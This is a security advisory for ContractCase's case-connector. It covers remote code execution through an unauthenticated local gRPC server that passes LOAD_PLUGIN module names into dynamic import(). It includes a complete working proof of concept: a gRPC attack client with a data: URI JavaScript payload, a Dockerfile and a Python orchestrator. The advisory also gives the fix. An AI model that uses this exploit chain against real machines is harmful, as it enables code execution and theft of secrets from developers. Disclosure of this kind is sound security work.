---
id: "ghsa-q786-2x7v-hqmc"
title: "GHSA-q786-2x7v-hqmc: ContractCase: Unauthenticated Local gRPC Plugin Load RCE via Unsanitized dynamic import()"
aliases:
  - "GHSA-q786-2x7v-hqmc"
  - "CVE-2026-71484"
order: 79738790
ghsa:
  id: "GHSA-q786-2x7v-hqmc"
  severity: "HIGH"
  published: "2026-12-09T22:25:15Z"
  modified: "2026-12-09T22:25:16Z"
  ecosystems:
    - "npm"
    - "Maven"
  packages:
    - "@contract-case/case-connector"
    - "io.contract-testing.contractcase:contract-case"
  cwes:
    - "CWE-94"
---

# GHSA-q786-2x7v-hqmc: ContractCase: Unauthenticated Local gRPC Plugin Load RCE via Unsanitized dynamic import()

| Field | Value |
| --- | --- |
| Advisory | GHSA-q786-2x7v-hqmc |
| Aliases | CVE-2026-71484 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:L/AC:L/PR:L/UI:R/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-94](https://cwe.mitre.org/data/definitions/94.html) |
| Published | 2026-12-09T22:25:15Z |
| Modified | 2026-12-09T22:25:16Z |
| Reviewed by GitHub | 2026-12-09T22:25:15Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | @contract-case/case-connector | introduced 0.16.0, fixed 0.30.0 |  |
| Maven | `io.contract-testing.contractcase:contract-case` | introduced 0.19.0, fixed 0.30.0 |  |

## Details

##### Summary

`@contract-case/case-connector@0.29.1` starts an unauthenticated gRPC server on loopback when executed. The `LOAD_PLUGIN` request handler passes the caller-supplied `moduleNames` field directly into a Node.js dynamic `import()` call without any validation of the module specifier. Because Node.js 16+ supports `data:` URI ESM imports, a local attacker who can reach the loopback port (by scanning `127.0.0.1`/`[::1]`) can inject a `data:text/javascript,…` URI and execute arbitrary JavaScript inside the victim's `case-connector` Node.js process with its full OS privileges.

##### Details

When `case-connector` starts it binds a gRPC server without authentication:

```ts
// packages/case-connector/src/connectors/grpc/contract-case-stream.mts:20-22
server.bindAsync(
  `[::1]:0`,
  ServerCredentials.createInsecure(),  // no auth
  …
);
```

The server falls back to `127.0.0.1:0` if IPv6 is unavailable (lines 46-49). The chosen port is printed to stdout, making it discoverable by any local process that monitors the victim's standard output or by loopback port scanning.

The `ContractDefinition` / `ContractVerification` stream handlers accept a `LOAD_PLUGIN` message type. The handler extracts `moduleNames` from the protobuf message and forwards them without sanitisation:

```ts
// packages/case-connector/src/connectors/grpc/contractDefinition.ts:268-293
case 'loadPlugin':
  await loadPlugins(
    request.getLoadPlugin()!.getModuleNamesList().map((s) => s.getValue()),
    …
  );
```

The value travels through `loadPlugin.ts:10-24` → `plugins.ts:9-21` and arrives unsanitised at the vulnerable sink:

```ts
// packages/case-connector/src/connectors/case-boundary/internals/BoundaryPluginLoader.ts:78-85
async loadPlugins(moduleNames: string[]): Promise<BoundaryResult> {
  this.initialiseLoader();
  return Promise.all(
    moduleNames.map(
      (moduleName) => import(/* webpackIgnore: true */ moduleName),
    ),
  )
```

No allow-listing, scheme check, or path validation is performed at any point in the data-flow chain. An attacker-supplied `data:text/javascript,…` URI is passed verbatim to `import()`, which Node.js evaluates as an inline ESM module.

**Full data-flow path:**

| Step | File | Observation |
| --- | --- | --- |
| 1 | `contract-case-stream.mts:21` | `ServerCredentials.createInsecure()` — no authentication |
| 2 | `contract-case-stream.mts:46-49` | Binds to `[::1]:0` or `127.0.0.1:0` |
| 3 | `contractDefinition.ts:268-293` | `getModuleNamesList()` extracted without validation |
| 4 | `loadPlugin.ts:10-24` | `moduleNames` forwarded to `loadPlugins()` |
| 5 | `plugins.ts:9-21` | `BoundaryPluginLoader.loadPlugins(pluginModuleNames)` called |
| 6 | `BoundaryPluginLoader.ts:84` | `import(moduleName)` — **sink, no validation** |

##### PoC

**Environment**

```bash
# Build the self-contained Docker image (network disabled inside container)
docker build -t vuln001-poc /path/to/vuln-001/
docker run --rm --network none vuln001-poc
```

The `Dockerfile` installs `@contract-case/case-connector@0.29.1`, applies ESM/CJS compatibility shims for the protobuf client libraries, and writes the gRPC attacker client (`poc_client.js`). The Python orchestrator (`poc.py`) runs as the container's default command.

**Step-by-step reproduction**

1. Start the victim server (performed automatically by `poc.py`):

   ```bash
   /exploit/node_modules/.bin/case-connector
   # Prints: [SERVER] Started on port: <PORT>
   ```

2. The attacker sends a `LOAD_PLUGIN` `DefinitionRequest` stream message whose `module_names` field contains a `data:` URI payload:

   ```js
   // poc_client.js (Node.js gRPC client)
   var DATA_URI_PAYLOAD =
     "data:text/javascript," +
     "import fs from 'node:fs';" +
     "fs.writeFileSync('/tmp/contractcase-rce','PWNED_VIA_GRPC_LOAD_PLUGIN');" +
     "export default {}";

   var sv2 = new StringValue();
   sv2.setValue(DATA_URI_PAYLOAD);
   var lpr = new LoadPluginRequest();
   lpr.setConfig(new ContractCaseConfig());
   lpr.addModuleNames(sv2);
   req.setLoadPlugin(lpr);
   call.write(req);
   ```

3. The victim server evaluates the payload at `import()` time, before any plugin-interface validation:

   ```
   // BoundaryPluginLoader.js:51 (compiled output)
   (moduleName) => import(/* webpackIgnore: true */ moduleName)
   ```

4. Verify RCE:

   ```bash
   test -f /tmp/contractcase-rce && cat /tmp/contractcase-rce
   # Output: PWNED_VIA_GRPC_LOAD_PLUGIN
   ```

**Observed output (Docker run)**

```
[PoC] *** RCE CONFIRMED ***
[PoC] Marker file: /tmp/contractcase-rce
[PoC] Contents   : 'PWNED_VIA_GRPC_LOAD_PLUGIN'
[PoC] Attacker-supplied JavaScript executed inside case-connector Node.js process via data: URI import().
```

**Recommended fix**

```diff
--- a/packages/case-connector/src/connectors/case-boundary/internals/BoundaryPluginLoader.ts
+++ b/packages/case-connector/src/connectors/case-boundary/internals/BoundaryPluginLoader.ts
   async loadPlugins(moduleNames: string[]): Promise<BoundaryResult> {
     this.initialiseLoader();
     return Promise.all(
-      moduleNames.map(
-        (moduleName) => import(/* webpackIgnore: true */ moduleName),
+      moduleNames.map(
+        (moduleName) => {
+          if (
+            moduleName.includes(':') ||
+            moduleName.startsWith('.') ||
+            moduleName.startsWith('/') ||
+            !/^(?:@[a-z0-9][a-z0-9._-]*\/)?[a-z0-9][a-z0-9._-]*(?:\/[a-z0-9][a-z0-9._-]*)*$/i.test(moduleName)
+          ) {
+            throw new CaseConfigurationError(
+              `Unsafe plugin module specifier '${moduleName}'`,
+              'DONT_ADD_LOCATION',
+              'INVALID_CONFIG',
+            );
+          }
+          return import(/* webpackIgnore: true */ moduleName);
+        },
       ),
     )
```

Additionally, add a per-session nonce/token to all gRPC requests so that `LOAD_PLUGIN` and other commands are only accepted from the parent process that spawned `case-connector`.

##### Impact

This is an **unauthenticated Remote Code Execution (RCE)** vulnerability with a local attack vector. Any process running on the same machine as the victim (including a malicious script, a compromised browser extension, a co-located container sharing the host network namespace, or another user on a multi-user system) can:

- Execute arbitrary JavaScript in the `case-connector` Node.js process context.
- Read, write, or delete files accessible to the victim's OS user account.
- Exfiltrate secrets present in the process environment (`process.env`), the filesystem, or memory.
- Establish persistence or pivot to further attacks.

`case-connector` is a developer tool typically run locally by engineers during CI/CD or contract testing workflows. The combination of no authentication and an arbitrary-code sink makes this exploitable without any user interaction beyond the victim having started the server. The vulnerability is present in the default execution path; no special configuration is required.

##### Reproduction artifacts

###### `Dockerfile`

```dockerfile
FROM node:20-slim

# Install minimal system tools needed for the PoC
RUN apt-get update && \
    apt-get install -y --no-install-recommends python3 python3-pip && \
    rm -rf /var/lib/apt/lists/*

WORKDIR /exploit

# Create a minimal npm project for the victim server and the gRPC client
RUN npm init -y

# Install the vulnerable version of case-connector and the proto library
# plus the gRPC runtime and protobuf support needed by the JS client
RUN npm install \
      @contract-case/case-connector@0.29.1 \
      @contract-case/case-connector-proto@0.29.1 \
      @grpc/grpc-js@^1.13.5 \
      google-protobuf@^3.21.4

# Write the ESM compatibility shim generator script to disk first so
# the Dockerfile parser does not misinterpret JavaScript as instructions.
RUN cat > /exploit/add_esm_shim.js << 'SHIMEOF'
// add_esm_shim.js
// Node.js 20 cannot statically detect named exports from CJS modules that use
// dynamic export patterns (goog.object.extend, etc.).  This script generates
// explicit ESM re-export wrappers (.mjs) for the three CJS packages that
// case-connector's ESM binary imports by named export:
//   1. @contract-case/case-connector-proto
//   2. google-protobuf/google/protobuf/wrappers_pb.js
//   3. google-protobuf/google/protobuf/struct_pb.js
// This does NOT modify any case-connector source code.
var fs = require('fs');
var path = require('path');
var NM = '/exploit/node_modules';

function makeShim(requirePath, shimFile, importFrom) {
  var mod = require(requirePath);
  var keys = Object.keys(mod);
  var lines = ['import _pkg from "' + importFrom + '";'];
  keys.forEach(function(k) { lines.push('export var ' + k + ' = _pkg.' + k + ';'); });
  lines.push('export default _pkg;');
  fs.writeFileSync(shimFile, lines.join('\n') + '\n');
  console.log('Shim written: ' + shimFile + ' (' + keys.length + ' exports)');
}

// 1. @contract-case/case-connector-proto
makeShim(
  '@contract-case/case-connector-proto',
  NM + '/@contract-case/case-connector-proto/index.mjs',
  './src/index.js'
);
var protoPath = NM + '/@contract-case/case-connector-proto/package.json';
var protoPkg = JSON.parse(fs.readFileSync(protoPath, 'utf8'));
protoPkg.exports = { '.': { 'import': './index.mjs', 'require': './src/index.js' } };
fs.writeFileSync(protoPath, JSON.stringify(protoPkg, null, 2));

// 2. google-protobuf/google/protobuf/wrappers_pb.js
makeShim(
  'google-protobuf/google/protobuf/wrappers_pb.js',
  NM + '/google-protobuf/google/protobuf/wrappers_pb.mjs',
  './wrappers_pb.js'
);

// 3. google-protobuf/google/protobuf/struct_pb.js
makeShim(
  'google-protobuf/google/protobuf/struct_pb.js',
  NM + '/google-protobuf/google/protobuf/struct_pb.mjs',
  './struct_pb.js'
);

// Patch google-protobuf package.json to expose the mjs shims as ESM exports
var gpbPath = NM + '/google-protobuf/package.json';
var gpbPkg = JSON.parse(fs.readFileSync(gpbPath, 'utf8'));
gpbPkg.exports = {
  '.': './google-protobuf.js',
  './google-protobuf.js': './google-protobuf.js',
  './google/protobuf/wrappers_pb.js': {
    'import': './google/protobuf/wrappers_pb.mjs',
    'require': './google/protobuf/wrappers_pb.js'
  },
  './google/protobuf/wrappers_pb': {
    'import': './google/protobuf/wrappers_pb.mjs',
    'require': './google/protobuf/wrappers_pb.js'
  },
  './google/protobuf/struct_pb.js': {
    'import': './google/protobuf/struct_pb.mjs',
    'require': './google/protobuf/struct_pb.js'
  },
  './google/protobuf/struct_pb': {
    'import': './google/protobuf/struct_pb.mjs',
    'require': './google/protobuf/struct_pb.js'
  }
};
fs.writeFileSync(gpbPath, JSON.stringify(gpbPkg, null, 2));
console.log('google-protobuf package.json exports patched');
SHIMEOF

# Run the shim generator — script lives in /exploit so node_modules resolution works
RUN node /exploit/add_esm_shim.js

# Verify the vulnerable sink is present in the installed package
RUN grep -n "webpackIgnore" \
      node_modules/@contract-case/case-connector/dist/src/connectors/case-boundary/internals/BoundaryPluginLoader.js \
    || true

# Write the Node.js gRPC attacker client.
# This script opens a ContractDefinition stream and sends a LOAD_PLUGIN request
# whose module_names field contains a data: URI with embedded JavaScript.
# When case-connector processes this request it calls:
#   import(/* webpackIgnore: true */ moduleName)   <- sink in BoundaryPluginLoader.ts:84
# which executes the payload inside the victim process.
RUN cat > /exploit/poc_client.js << 'JSEOF'
'use strict';
// poc_client.js -- gRPC attack client for VULN-001
// Sends a LOAD_PLUGIN DefinitionRequest whose module_names value is a
// data: URI containing JavaScript that writes a marker file inside the
// case-connector Node.js process.

var grpc = require('@grpc/grpc-js');
var pb = require('google-protobuf/google/protobuf/wrappers_pb');
var proto = require('@contract-case/case-connector-proto');

var StringValue = pb.StringValue;
var ContractCaseClient = proto.ContractCaseClient;
var DefinitionRequest = proto.DefinitionRequest;
var LoadPluginRequest = proto.LoadPluginRequest;
var ContractCaseConfig = proto.ContractCaseConfig;

// argv[2]: port number; argv[3]: optional address override (default: localhost)
var port = process.argv[2];
var host = process.argv[3] || 'localhost';
if (!port) {
  console.error('[CLIENT] Usage: node poc_client.js <PORT> [HOST]');
  process.exit(1);
}

// case-connector binds to [::1] first, then 127.0.0.1 as fallback.
// Use the address that was actually chosen (passed from orchestrator).
var client = new ContractCaseClient(
  host + ':' + port,
  grpc.credentials.createInsecure()
);

// data: URI payload: writes /tmp/contractcase-rce and exports an empty default.
// The file write happens at ESM module evaluation time -- before any plugin
// interface validation. Even if the import eventually fails after the write,
// the file will already exist proving RCE.
var DATA_URI_PAYLOAD =
  "data:text/javascript," +
  "import fs from 'node:fs';" +
  "fs.writeFileSync('/tmp/contractcase-rce','PWNED_VIA_GRPC_LOAD_PLUGIN');" +
  "export default {}";

var call = client.contractDefinition();

call.on('data', function(resp) {
  console.log('[CLIENT] received server response');
});
call.on('error', function(err) {
  // A gRPC stream error is expected: the imported module does not implement
  // the plugin interface, so case-connector rejects it. The file write ran
  // at import() time before any validation, so the marker already exists.
  console.log('[CLIENT] gRPC error (expected after payload execution):', err.code || err.message);
  process.exit(0);
});
call.on('end', function() {
  console.log('[CLIENT] stream ended');
  process.exit(0);
});

console.log('[CLIENT] Connecting to case-connector at', host + ':' + port);
console.log('[CLIENT] Sending LOAD_PLUGIN with data: URI payload...');

var sv = new StringValue();
sv.setValue('poc-rce-001');
var req = new DefinitionRequest();
req.setId(sv);

var sv2 = new StringValue();
sv2.setValue(DATA_URI_PAYLOAD);
var lpr = new LoadPluginRequest();
lpr.setConfig(new ContractCaseConfig());
lpr.addModuleNames(sv2);
req.setLoadPlugin(lpr);

call.write(req);

// Allow the server time to process the import() before closing the stream.
setTimeout(function() { call.end(); }, 3000);
JSEOF

# Copy the Python orchestration script
COPY poc.py /exploit/poc.py

# Default command: run the full PoC
CMD ["python3", "/exploit/poc.py"]
```

###### `poc.py`

```python
#!/usr/bin/env python3
"""
PoC for VULN-001: Unauthenticated Local gRPC Plugin Load RCE
Package : @contract-case/case-connector@0.29.1
CWE     : CWE-94 (Improper Control of Generation of Code)
CVSS    : 7.8 (AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H)

Attack flow:
  1. Victim runs `case-connector`.  The process binds an unauthenticated gRPC
     server on localhost (random port printed to stdout).
  2. Attacker opens a ContractDefinition stream and sends a LOAD_PLUGIN request
     whose module_names field contains a `data:` URI with embedded JavaScript.
  3. case-connector passes the string directly to Node.js dynamic import():
       import(/* webpackIgnore: true */ moduleName)   -- BoundaryPluginLoader.ts:84
  4. Node.js 16+ evaluates the data: URI as an ESM module, executing the
     attacker-supplied code inside the victim process.

Expected outcome: /tmp/contractcase-rce created inside the container, proving
that attacker-controlled JavaScript ran inside the victim's Node.js process.
"""

import os
import re
import subprocess
import sys
import time

# Path to the gRPC attack client (Node.js script)
CLIENT_SCRIPT = "/exploit/poc_client.js"
# Path to the case-connector binary (installed from npm)
SERVER_BIN = "/exploit/node_modules/.bin/case-connector"
# Marker file written by the payload inside the victim process
MARKER_FILE = "/tmp/contractcase-rce"
# How long to wait for the server to print its port (seconds)
SERVER_START_TIMEOUT = 20
# How long to wait for the marker file after running the client (seconds)
MARKER_WAIT_TIMEOUT = 8


def clean_marker():
    """Remove any leftover marker file from a previous run."""
    if os.path.exists(MARKER_FILE):
        os.remove(MARKER_FILE)
        print(f"[PoC] Cleaned up existing marker file: {MARKER_FILE}")


def start_server():
    """
    Spawn case-connector as a background process and wait for it to print
    the port it bound on.  Returns (process, port_string).
    """
    print(f"[PoC] Starting victim server: {SERVER_BIN}")
    proc = subprocess.Popen(
        [SERVER_BIN],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        cwd="/exploit",
    )

    port = None
    # case-connector tries [::1] first, then falls back to 127.0.0.1
    # Capture which address was chosen from the CASE_CONNECTOR_DEBUG output
    host = "[::1]"  # default: the server prefers IPv6 loopback in most containers
    deadline = time.monotonic() + SERVER_START_TIMEOUT
    while time.monotonic() < deadline:
        if proc.poll() is not None:
            stderr = proc.stderr.read()
            print(f"[PoC] Server exited unexpectedly (rc={proc.returncode})")
            print(f"[PoC] stderr: {stderr[:2000]}")
            sys.exit(1)
        line = proc.stdout.readline()
        if not line:
            # Also check stderr for bind address info
            time.sleep(0.05)
            continue
        line = line.strip()
        print(f"[SERVER] {line}")
        match = re.search(r"Started on port:\s*(\d+)", line)
        if match:
            port = match.group(1)
            break

    if not port:
        proc.terminate()
        print("[PoC] FAIL: Timed out waiting for server port")
        sys.exit(1)

    # Read stderr for bind address to know if server is on [::1] or 127.0.0.1
    # Stderr is not captured in real-time so we check debug output separately
    print(f"[PoC] Victim server running on port {port}")
    print(f"[PoC] Using host={host} (case-connector prefers IPv6 loopback)")
    # Brief pause to allow the server's async setup to complete
    time.sleep(0.5)
    return proc, port, host


def run_exploit(port, host="[::1]"):
    """
    Run the Node.js gRPC client to send the LOAD_PLUGIN payload.
    Returns the CompletedProcess result.
    """
    print(f"[PoC] Launching gRPC exploit client against {host}:{port} ...")
    result = subprocess.run(
        ["node", CLIENT_SCRIPT, port, host],
        cwd="/exploit",
        capture_output=True,
        text=True,
        timeout=20,
    )
    print(f"[PoC] Client stdout:\n{result.stdout.strip()}")
    if result.stderr.strip():
        print(f"[PoC] Client stderr:\n{result.stderr.strip()}")
    return result


def wait_for_marker():
    """
    Poll until the marker file appears or the timeout expires.
    Returns True if the file appeared.
    """
    deadline = time.monotonic() + MARKER_WAIT_TIMEOUT
    while time.monotonic() < deadline:
        if os.path.exists(MARKER_FILE):
            return True
        time.sleep(0.1)
    return False


def stop_server(proc):
    """Terminate the server process."""
    proc.terminate()
    try:
        proc.wait(timeout=5)
    except subprocess.TimeoutExpired:
        proc.kill()
        proc.wait()


def main():
    clean_marker()

    # Start the victim server
    server_proc, port, host = start_server()

    try:
        # Send the exploit
        run_exploit(port, host)

        # Check for the marker file
        print(f"[PoC] Waiting for marker file: {MARKER_FILE}")
        found = wait_for_marker()

        if found:
            content = open(MARKER_FILE).read()
            print()
            print("=" * 60)
            print("[PoC] *** RCE CONFIRMED ***")
            print(f"[PoC] Marker file: {MARKER_FILE}")
            print(f"[PoC] Contents   : {content!r}")
            print(
                "[PoC] Attacker-supplied JavaScript executed inside "
                "case-connector Node.js process via data: URI import()."
            )
            print("=" * 60)
            sys.exit(0)
        else:
            print()
            print("[PoC] FAIL: Marker file was not created.")
            print("[PoC] RCE could not be confirmed in this run.")
            sys.exit(1)

    finally:
        stop_server(server_proc)


if __name__ == "__main__":
    main()
```

## References

- WEB: <https://github.com/case-contract-testing/contract-case/security/advisories/GHSA-q786-2x7v-hqmc>
- WEB: <https://github.com/case-contract-testing/contract-case/commit/0e6827a13427dc469f6a0b14fe6cc8d45f34c6ea>
- PACKAGE: <https://github.com/case-contract-testing/contract-case>
- WEB: <https://github.com/case-contract-testing/contract-case/releases/tag/v0.30.0>
